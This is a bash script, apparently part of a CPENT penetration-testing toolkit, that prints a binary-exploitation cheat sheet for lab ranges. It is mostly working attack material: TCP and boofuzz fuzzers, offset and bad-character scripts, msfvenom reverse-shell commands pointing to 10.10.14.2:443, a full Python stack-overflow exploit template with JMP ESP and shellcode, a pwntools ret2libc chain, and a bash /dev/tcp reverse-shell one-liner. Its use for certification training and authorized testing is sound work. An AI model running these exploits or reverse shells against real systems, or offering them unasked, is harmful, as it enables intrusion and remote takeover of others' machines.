#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Binary Exploitation / BOF Helper
#
# Usage:
#   ./bof_helper.sh [section]
#
# Sections: fuzz | pattern | badchars | checksec | jmpesp | shellcode |
#           template | rop | all
#
# Generates patterns, bad-char test strings, exploit templates,
# and msfvenom commands for the Binary Exploitation range.
# Authorized lab/assessment environments only.
# ============================================================

set -u

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; RED='\033[0;31m'; NC='\033[0m'

banner() {
    echo -e "${CYAN}"
    echo "============================================================"
    echo "         CPENT BINARY EXPLOITATION HELPER"
    echo "============================================================"
    echo -e "${NC}"
}

section() { echo -e "\n${GREEN}═══ $1 ═══${NC}\n"; }
cmd()     { echo -e "  ${YELLOW}\$ ${NC}$1"; }
note()    { echo -e "  ${BLUE}[*]${NC} $1"; }
warn()    { echo -e "  ${RED}[!]${NC} $1"; }

show_fuzz() {
    section "0. FUZZING METHODOLOGY (find the crash before hunting the offset)"

    note "Goal: find the minimum input length/shape that crashes the"
    note "service, before spending time on offset/badchar work."
    echo
    note "Generic Python TCP fuzzer (increasing buffer sizes):"
    cat <<'PYEOF'
  #!/usr/bin/env python3
  import socket, sys, time

  TARGET = "<TARGET_IP>"
  PORT   = <TARGET_PORT>
  PREFIX = b"OVERFLOW1 "     # some services need a valid command prefix

  sizes = [100, 200, 300, 500, 800, 1000, 1500, 2000, 3000, 5000]

  for size in sizes:
      buf = PREFIX + b"A" * size
      try:
          s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
          s.settimeout(5)
          s.connect((TARGET, PORT))
          s.send(buf + b"\r\n")
          s.close()
          print(f"[*] Sent {size} bytes")
      except Exception as e:
          print(f"[!] Crash suspected at {size} bytes: {e}")
          sys.exit(0)
      time.sleep(1)
PYEOF
    echo
    note "Boofuzz block-based protocol fuzzer (stateful, coverage of"
    note "multiple commands/fields - use when a single buffer isn't"
    note "enough, e.g. FTP/custom TCP protocols):"
    cat <<'PYEOF'
  from boofuzz import *

  session = Session(target=Target(
      connection=SocketConnection("<TARGET_IP>", <TARGET_PORT>, proto='tcp')
  ))

  s_initialize("stage1")
  s_string("OVERFLOW1", fuzzable=False)
  s_delim(" ", fuzzable=False)
  s_string("FUZZ", fuzzable=True)

  session.connect(s_get("stage1"))
  session.fuzz()
PYEOF
    echo
    note "SPIKE (classic, good for line-based protocols):"
    cmd "generic_send_tcp <TARGET_IP> <PORT> ./stage1.spk 0 0"
    note "  stage1.spk example:"
    echo "    s_string(\"OVERFLOW1 \");"
    echo "    s_string_variable(\"FUZZ\");"
    echo
    note "AFL++ / AFL for local binaries with file/stdin input:"
    cmd "afl-fuzz -i ./seeds -o ./findings -- ./vulnerable_binary @@"
    note "  Requires AFL-instrumented build (afl-clang-fast/afl-gcc) or"
    note "  QEMU mode (-Q) for a black-box binary without recompiling:"
    cmd "afl-fuzz -Q -i ./seeds -o ./findings -- ./vulnerable_binary @@"
    echo
    warn "Once the service/binary crashes, move to the 'pattern'"
    warn "section to pin down the exact EIP/RIP offset."
}

show_pattern() {
    section "1. PATTERN CREATE / OFFSET"

    note "Generate a unique pattern to find EIP/RIP offset:"
    cmd "msf-pattern_create -l 2000"
    cmd "msf-pattern_create -l 5000"
    echo
    note "Send the pattern to the target service, note the crash value"
    note "Find the offset from the crash value:"
    cmd "msf-pattern_offset -l 2000 -q <EIP_VALUE>"
    cmd "msf-pattern_offset -l 2000 -q 41386241"
    echo
    note "Verify: send 'A'*offset + 'BBBB' → EIP should be 42424242"
    cmd "python3 -c \"print('A'*<OFFSET> + 'BBBB')\" | nc <TARGET> <PORT>"
    echo

    note "PYTHON OFFSET VERIFICATION SCRIPT:"
    cat <<'PYEOF'
  import socket
  OFFSET = 1234  # replace with your offset
  buf = b"A" * OFFSET + b"BBBB" + b"C" * 200
  s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
  s.connect(("<TARGET>", <PORT>))
  s.send(buf)
  s.close()
PYEOF
}

show_badchars() {
    section "2. BAD CHARACTER IDENTIFICATION"

    note "Send all bytes \\x01-\\xff after controlling EIP"
    note "Compare memory in debugger — missing/mangled bytes are bad chars"
    note "\\x00 is almost always bad"
    echo
    note "Bad char test string (Python):"
    cat <<'PYEOF'
  badchars = (
    b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f"
    b"\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f"
    b"\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f"
    b"\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f"
    b"\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f"
    b"\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f"
    b"\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f"
    b"\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f"
    b"\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f"
    b"\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f"
    b"\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf"
    b"\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf"
    b"\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf"
    b"\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf"
    b"\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef"
    b"\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff"
  )
  # Send: b"A"*OFFSET + b"BBBB" + badchars
PYEOF
    echo
    note "Common bad chars: \\x00 \\x0a \\x0d \\x20 \\x25 \\x2b \\x2f"
}

show_checksec() {
    section "3. CHECKSEC — Binary Protection Analysis"

    note "Check what protections are enabled on the binary:"
    cmd "checksec --file=./vulnerable_binary"
    echo
    echo "  NX (DEP)    — No-Execute stack → need ROP"
    echo "  ASLR        — Address randomization → need info leak or partial overwrite"
    echo "  PIE         — Position-independent → all addresses randomized"
    echo "  Canary      — Stack cookie → need leak or format string"
    echo "  RELRO       — GOT protection (Partial/Full)"
    echo
    note "If NX is OFF and no ASLR → classic JMP ESP + shellcode works"
    note "If NX is ON → need ROP chain (§rop section)"
    echo
    cmd "file ./vulnerable_binary              # arch (x86/x64/ARM)"
    cmd "ldd ./vulnerable_binary               # linked libraries"
    cmd "readelf -h ./vulnerable_binary         # entry point, arch"
}

show_jmpesp() {
    section "4. JMP ESP / RETURN ADDRESS"

    note "Find a JMP ESP (\\xff\\xe4) in a module WITHOUT ASLR/DEP:"
    echo
    note "Immunity Debugger + mona:"
    cmd "!mona modules"
    note "  → Look for: Rebase=False, SafeSEH=False, ASLR=False, NXCompat=False"
    cmd "!mona find -s \"\\xff\\xe4\" -m <module_name>"
    note "  → JMP ESP address (use in little-endian in exploit)"
    echo

    note "Alternative — using msf-nasm_shell:"
    cmd "msf-nasm_shell"
    cmd "nasm> jmp esp"
    note "  → FFE4"
    echo

    note "Alternative — using ROPgadget:"
    cmd "ROPgadget --binary ./vulnerable_binary | grep 'jmp esp'"
    cmd "ROPgadget --binary ./vulnerable_binary | grep 'call esp'"
    echo

    note "Alternative — objdump:"
    cmd "objdump -d ./vulnerable_binary | grep -i 'ff e4'"
    echo

    warn "REMEMBER: x86 is LITTLE-ENDIAN"
    warn "  Address 0x625011AF → write as \\xAF\\x11\\x50\\x62 in exploit"
}

show_shellcode() {
    section "5. MSFVENOM SHELLCODE GENERATION"

    note "Windows reverse shell (exclude bad chars):"
    cmd "msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.2 LPORT=443 -f python -b '\\x00\\x0a\\x0d' EXITFUNC=thread -v sc"
    echo
    note "Windows reverse shell (staged meterpreter):"
    cmd "msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.2 LPORT=443 -f python -b '\\x00\\x0a\\x0d' -v sc"
    echo
    note "Linux reverse shell:"
    cmd "msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.14.2 LPORT=443 -f python -b '\\x00' -v sc"
    echo
    note "Linux x64 reverse shell:"
    cmd "msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.2 LPORT=443 -f python -b '\\x00' -v sc"
    echo
    note "Raw format for manual exploit:"
    cmd "msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.2 LPORT=443 -f raw -b '\\x00\\x0a\\x0d' -o shellcode.bin"
    echo
    note "List all payloads for a platform:"
    cmd "msfvenom --list payloads | grep windows/shell"
    cmd "msfvenom --list payloads | grep linux/x86"
}

show_template() {
    section "6. PYTHON EXPLOIT TEMPLATE"

    note "Classic x86 stack buffer overflow exploit:"
    cat <<'PYEOF'
  #!/usr/bin/env python3
  import socket
  import struct

  TARGET = "<TARGET_IP>"
  PORT   = <TARGET_PORT>
  OFFSET = <OFFSET>         # from msf-pattern_offset

  # JMP ESP address (little-endian) — from mona/ROPgadget
  JMP_ESP = struct.pack("<I", 0x625011AF)

  # msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.2 LPORT=443
  #          -f python -b '\x00\x0a\x0d' EXITFUNC=thread -v sc
  sc  = b""
  sc += b"\xdb\xc0\xd9\x74\x24..."   # paste msfvenom output here

  NOP = b"\x90" * 16   # NOP sled

  payload  = b"A" * OFFSET
  payload += JMP_ESP
  payload += NOP
  payload += sc

  s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
  s.connect((TARGET, PORT))
  # s.recv(1024)           # receive banner if needed
  s.send(payload)
  s.close()
  print("[+] Payload sent! Check your listener: nc -lvnp 443")
PYEOF
    echo
    note "Start listener: nc -lvnp 443"
}

show_rop() {
    section "7. ROP (Return-Oriented Programming) — when NX/DEP is ON"

    note "Find gadgets:"
    cmd "ROPgadget --binary ./vulnerable_binary"
    cmd "ROPgadget --binary ./vulnerable_binary --ropchain"
    cmd "ropper --file ./vulnerable_binary --search 'pop rdi'"
    echo

    note "Common ROP strategies:"
    echo "  ret2libc    — call system(\"/bin/sh\") using libc addresses"
    echo "  ret2syscall — chain gadgets to invoke execve()"
    echo "  mprotect    — make stack executable, then jump to shellcode"
    echo

    note "Pwntools ROP example:"
    cat <<'PYEOF'
  from pwn import *

  elf = ELF('./vulnerable_binary')
  rop = ROP(elf)
  libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

  # ret2libc: system("/bin/sh")
  rop.call('system', [next(libc.search(b'/bin/sh'))])
  payload = b"A" * OFFSET + rop.chain()

  p = remote("<TARGET>", <PORT>)
  p.sendline(payload)
  p.interactive()
PYEOF
    echo
    note "Linux reverse shell one-liner (after landing a shell):"
    cmd "bash -i >& /dev/tcp/10.10.14.2/443 0>&1"
}

usage() {
    banner
    echo "Usage: $0 [section]"
    echo
    echo "Sections:"
    echo "  fuzz       Fuzzing methodology (Python/boofuzz/SPIKE/AFL++)"
    echo "  pattern    Pattern create/offset for EIP control"
    echo "  badchars   Bad character test string generator"
    echo "  checksec   Binary protection analysis"
    echo "  jmpesp     JMP ESP / return address finding"
    echo "  shellcode  msfvenom shellcode generation"
    echo "  template   Python exploit template"
    echo "  rop        ROP techniques (NX/DEP bypass)"
    echo "  all        Print everything"
    echo
}

main() {
    banner
    case "${1:-all}" in
        fuzz)      show_fuzz ;;
        pattern)   show_pattern ;;
        badchars)  show_badchars ;;
        checksec)  show_checksec ;;
        jmpesp)    show_jmpesp ;;
        shellcode) show_shellcode ;;
        template)  show_template ;;
        rop)       show_rop ;;
        all)
            show_fuzz; show_pattern; show_badchars; show_checksec
            show_jmpesp; show_shellcode; show_template; show_rop
            ;;
        *) usage; exit 1 ;;
    esac
}

main "$@"
